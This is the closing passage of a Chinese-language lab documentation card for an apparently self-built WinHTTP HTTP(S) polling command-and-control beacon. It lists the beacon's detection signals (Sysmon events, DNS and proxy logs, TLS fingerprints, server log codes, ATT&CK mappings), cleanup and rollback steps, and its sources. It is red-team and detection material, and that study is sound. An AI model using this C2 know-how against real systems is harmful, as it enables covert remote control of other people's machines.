- 主机网络事件：Sysmon 事件 ID 3（NetworkConnect，默认禁用，需按目标端口/映像选择性开启）记录 `Image`、`ProcessGuid`、`Protocol`、`SourceIp`、`DestinationIp`、`DestinationPort`，表现为同一进程按 `interval ± jitter` 周期连接 `<C2_HOST>:<C2_PORT>`；事件 ID 22（DnsQuery）在 `<C2_HOST>` 为域名时记录解析的 `QueryName`、`QueryResults`、`Image`、`ProcessId`，首次注册、缓存过期或 TTL 到期时出现。进程侧辅以事件 ID 1（ProcessCreate，命令行与哈希）和事件 ID 7（ImageLoad，加载 `winhttp.dll`）；本卡不写盘，事件 ID 11（FileCreate）仅在用户自行放置配置或重定向日志时出现。字段说明见 [Sysmon 事件（Microsoft Learn）](https://learn.microsoft.com/en-us/windows/security/operating-system-security/sysmon/sysmon-events) 与 Sysmon 下载页的事件表。
- WinHTTP ETW：WinHTTP 栈的调试追踪可用 `netsh trace start ... provider=Microsoft-Windows-WinHttp` 采集（第三方 Broadcom 知识库的 WinHTTP 日志采集步骤）；Wireshark 的 `etwdump` 把 `Microsoft-Windows-WebIO` 列为 WinHTTP 的加密前（pre-encryption）捕获提供程序。两个提供程序的具体事件 ID/任务字段随系统版本与 manifest 变化，本机未抓取，**精确事件号与字段写卡时回填**。
- 代理、DNS 与 TLS：`AUTOMATIC_PROXY` 下若测试机配置了系统代理，代理日志会出现到 `<C2_HOST>:<C2_PORT>` 的 CONNECT 隧道记录与固定会话节奏；出口 DNS 日志出现 `<C2_HOST>` 的周期性解析。TLS 观测为 SNI=`<C2_HOST>`（域名为宿主时）、证书链（自签测试 CA 不是公共受信 CA）、ALPN 协商结果与客户端 JA3/JA4 指纹；JA3/JA4 由操作系统 Schannel 与系统版本决定，本卡不设置 TLS 扩展，不能据此固定指纹。HTTP 请求头 UA 固定为 `CSKF-Lab-Beacon/1.0`，仅在 TLS 被中间终止或明文实验时可见，不应把“看到该 UA”当作唯一判据。
- 服务端与协议侧：按 D04 日志，`register.ok` 在启动或会话失效后出现一次，`poll.empty`/`poll.task` 按 `interval ± jitter` 周期出现，`result.complete`/`result.frag` 仅在任务后出现；异常时集中出现 `401 E_AUTH`（令牌错误）、`429 E_RATE_LIMIT`（轮询间隔小于 `poll_min_gap_s`）、`404 E_NOT_FOUND`（会话失效或路径错误）或 `409 E_CONFLICT`/`E_FRAG`。日志中的 `session_id`/`task_id` 与信封 `sid`/`tid` 一一对应，可把代理、DNS、服务端记录串联起来。
- ATT&CK 对照：T1071.001（Application Layer Protocol: Web Protocols，`https://attack.mitre.org/techniques/T1071/001/`，命令与控制战术，2026-12-22 核对）与 T1573.001（Encrypted Channel: Symmetric Cryptography，与 D04 第 15 节一致，未单独抓取页面）。库内可衔接资料：[C2 流量与协议特征检测映射](../../C2流量与协议特征/检测映射.md)（§2.2 HTTP(S)/Malleable profile、§2.3 TLS 指纹）、[控制通道的审计、隔离、可停止性与检测关联](../../控制通道审计隔离与停止条件.md)（出站与回连路径、停用与清理）、[Sysmon 日志采集](../../../../检测响应/Sysmon日志采集/README.md)；库内专门的 ATT&CK 技术映射条目：写卡时回填。

## 清理与回滚

- 停止程序：前台运行时按 Ctrl+C（在 ≤200ms 内退出 0 并写 `beacon.stop`），或在隔离靶场用 `taskkill /IM HTTP轮询WinHTTP.exe /F` 结束自建进程；用 `tasklist | findstr HTTP轮询WinHTTP` 确认没有残留进程。
- 删除编译产物与临时文件：`HTTP轮询WinHTTP.exe`、`HTTP轮询WinHTTP.obj`、运行日志重定向文件（如 `beacon.jsonl`）、为编译临时创建的 `cskf.json`；确认仓库与工作目录中没有这些文件。
- 清除令牌：删除当前 shell 会话中的 `CSKF_AUTH_TOKEN`（Bash `unset CSKF_AUTH_TOKEN`，PowerShell `Remove-Item Env:CSKF_AUTH_TOKEN`），在服务端轮换或吊销测试令牌并同步修改未入库的本地配置；检查重定向日志中不含令牌（程序只写 `auth_token=***`）。
- 清理靶场服务端与证书（按 D04 第 16 节）：停止自研服务端并确认 `<C2_PORT>` 不再监听、清空测试会话/任务/结果数据；若为自签测试 CA 导入过测试机信任库，从“受信任的根证书颁发机构”删除该测试证书（或删除测试虚拟机快照），删除 `<TLS_CA>`、`<TLS_CERT>`、`<TLS_KEY>` 等实验文件；如曾修改系统代理，恢复原设置。
- 复验：重新连接 `https://<C2_HOST>:<C2_PORT><URI>/healthz` 应因连接关闭或证书已移除而失败；`Get-ChildItem` 检查工作目录只剩源码；`cl`/`g++` 生成的中间文件已删除；`CSKF_*` 环境变量在普通新会话中不存在。

## 来源与许可

### 库内文件

- [数据契约](../../../../../项目文档/数据契约.md)：代码卡卡头、代码单元、收尾四节与写入边界。
- [写作规范](../../../../../项目文档/写作规范.md)：写法与详尽注释要求。
- [代码卡组装公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02）：占位符、配置注入、日志字段、退出码与短码。
- [协议与帧格式约定](../协议与帧格式约定.md)（R-C2X-D03）：`beacon`/`task`/`result`/`ack`/`error` 信封字段、`enc` 编码与分片规则。
- [自研 HTTP(S) C2 服务端 API 契约](../server/API契约.md)（R-C2X-D04）：`/register`、`/poll`、`/result` 的请求响应、鉴权、状态码与错误信封。
- [控制通道与远程任务代码卡 README](../README.md)：目录导航与 R-C2X-01 的用途、依赖说明。
- [C2 流量与协议特征检测映射](../../C2流量与协议特征/检测映射.md)、[控制通道审计隔离与停止条件](../../控制通道审计隔离与停止条件.md)、[Sysmon 日志采集 README](../../../../检测响应/Sysmon日志采集/README.md)：检测观测衔接资料（均只作相对链接，未复制其内容）。
- [RED-C2X-HANDOFF.md](../../../../../RED-C2X-HANDOFF.md)：R-C2X-01 需求行、使用说明与完成标准。

### 官方文档与第三方资料（取得日期 2026-12-22）

| 来源 | URL | 核对内容 |
| --- | --- | --- |
| Microsoft Learn：WinHttpOpen | <https://learn.microsoft.com/en-us/windows/win32/api/winhttp/nf-winhttp-winhttpopen> | 签名、`WINHTTP_ACCESS_TYPE_*`（`AUTOMATIC_PROXY` 为 Windows 8.1+）、`WINHTTP_FLAG_ASYNC`、返回 `HINTERNET` |
| Microsoft Learn：WinHttpConnect | <https://learn.microsoft.com/en-us/windows/win32/api/winhttp/nf-winhttp-winhttpconnect> | 签名、`INTERNET_DEFAULT_HTTP_PORT`/`HTTPS_PORT`、同步返回连接句柄、真实连接由后续请求建立 |
| Microsoft Learn：WinHttpOpenRequest | <https://learn.microsoft.com/en-us/windows/win32/api/winhttp/nf-winhttp-winhttpopenrequest> | 签名、`pwszVerb`/`pwszObjectName`/`dwFlags`（`WINHTTP_FLAG_SECURE` 启用 TLS） |
| Microsoft Learn：WinHttpAddRequestHeaders | <https://learn.microsoft.com/en-us/windows/win32/api/winhttp/nf-winhttp-winhttpaddrequestheaders> | 签名、`dwHeadersLength=-1L`、`WINHTTP_ADDREQ_FLAG_ADD`/`REPLACE`、重定向时头会随请求转移的提示 |
| Microsoft Learn：WinHttpSendRequest | <https://learn.microsoft.com/en-us/windows/win32/api/winhttp/nf-winhttp-winhttpsendrequest> | 签名、`lpOptional`/`dwOptionalLength`/`dwTotalLength`（作为 `Content-Length`）、缓冲须保留到 `WinHttpReceiveResponse` 完成 |
| Microsoft Learn：WinHttpReceiveResponse | <https://learn.microsoft.com/en-us/windows/win32/api/winhttp/nf-winhttp-winhttpreceiveresponse> | 签名、须在 `SendRequest` 之后、`QueryHeaders`/`ReadData` 之前调用；超时/解析/连接错误码 |
| Microsoft Learn：WinHttpQueryHeaders | <https://learn.microsoft.com/en-us/windows/win32/api/winhttp/nf-winhttp-winhttpqueryheaders> | 签名、`WINHTTP_QUERY_STATUS_CODE` + `WINHTTP_QUERY_FLAG_NUMBER`、`ERROR_INSUFFICIENT_BUFFER`、`WINHTTP_NO_HEADER_INDEX` |
| Microsoft Learn：WinHttpReadData | <https://learn.microsoft.com/en-us/windows/win32/api/winhttp/nf-winhttp-winhttpreaddata> | 签名、同步模式下读到 0 字节表示响应结束、chunked 由 WinHTTP 去分块、`RESPONSE_DRAIN_OVERFLOW` |
| Microsoft Learn：WinHttpQueryDataAvailable | <https://learn.microsoft.com/en-us/windows/win32/api/winhttp/nf-winhttp-winhttpquerydataavailable> | 签名与“不要用可用量判断响应结束、以 `WinHttpReadData` 返回 0 为准”的说明 |
| Microsoft Learn：WinHttpSetTimeouts | <https://learn.microsoft.com/en-us/windows/win32/api/winhttp/nf-winhttp-winhttpsettimeouts> | 签名、解析/连接/发送/接收超时默认值（无限/60s/30s/30s）、0 或 -1 为无限 |
| Microsoft Learn：WinHttpSetOption 与 Option Flags | <https://learn.microsoft.com/en-us/windows/win32/api/winhttp/nf-winhttp-winhttpsetoption>、<https://learn.microsoft.com/en-us/windows/win32/winhttp/option-flags> | 选项句柄类型、`WINHTTP_OPTION_SECURITY_FLAGS`（证书忽略标志）、`WINHTTP_OPTION_REDIRECT_POLICY`、超时与 HTTP 协议选项 |
| Microsoft Learn：About WinHTTP | <https://learn.microsoft.com/en-us/windows/win32/winhttp/about-winhttp> | WinHTTP 与 WinINet 的定位差异、TLS 由系统 Schannel 协商、不要在生产中忽略证书错误 |
| Microsoft Learn：Sysmon 事件 | <https://learn.microsoft.com/en-us/windows/security/operating-system-security/sysmon/sysmon-events> | 事件 ID 3（Network Connect，默认禁用）、事件 ID 22（DNS Query）字段与用途 |
| Microsoft Sysinternals：Sysmon | <https://learn.microsoft.com/en-us/sysinternals/downloads/sysmon> | 事件筛选条目表（ID 1/3/7/11/22）与 NetworkConnect/DnsQuery 配置示例 |
| MITRE ATT&CK：T1071.001 | <https://attack.mitre.org/techniques/T1071/001/> | Application Layer Protocol: Web Protocols（命令与控制战术，最后修改 2026-09-11） |
| Microsoft Learn：RFC 6750/9110/6585 相关内容（经 D04 引用） | <https://www.rfc-editor.org/rfc/rfc6750.html>、<https://www.rfc-editor.org/rfc/rfc9110.html>、<https://www.rfc-editor.org/rfc/rfc6585.html> | `Authorization: Bearer`、401 `WWW-Authenticate`、204 无内容、429 `Retry-After`（D04 第 12 节已核对，本卡沿用） |
| Broadcom 知识库：WinHTTP 事件日志采集（第三方） | <https://knowledge.broadcom.com/external/article/408073/how-to-generate-a-winhttp-event-log-for.html> | `netsh trace start ... provider=Microsoft-Windows-WinHttp` 的采集用法 |
| Wireshark Wiki：CaptureSetup/ETW/HTTPS（第三方） | <https://wiki.wireshark.org/CaptureSetup/ETW/HTTPS> | `etwdump` 将 `Microsoft-Windows-WebIO` 列为 WinHTTP（pre-encryption）提供程序 |

### 许可

本卡源码与文字为项目原创内容，采用 MIT 许可，编写日期 2026-12-22。Windows SDK、WinHTTP 文档与 Sysmon 文档归 Microsoft 所有，ATT&CK 归 The MITRE Corporation 所有，第三方知识库与 Wiki 内容归各自发布方所有，仅作出处标注，未复制其代码或正文。示例中的 `sid`、`tid`、令牌、时间戳、主机名与用户名均为虚构测试值；文中不含真实 C2 地址、真实令牌、凭据与密钥。

取得日期：2026-12-22。
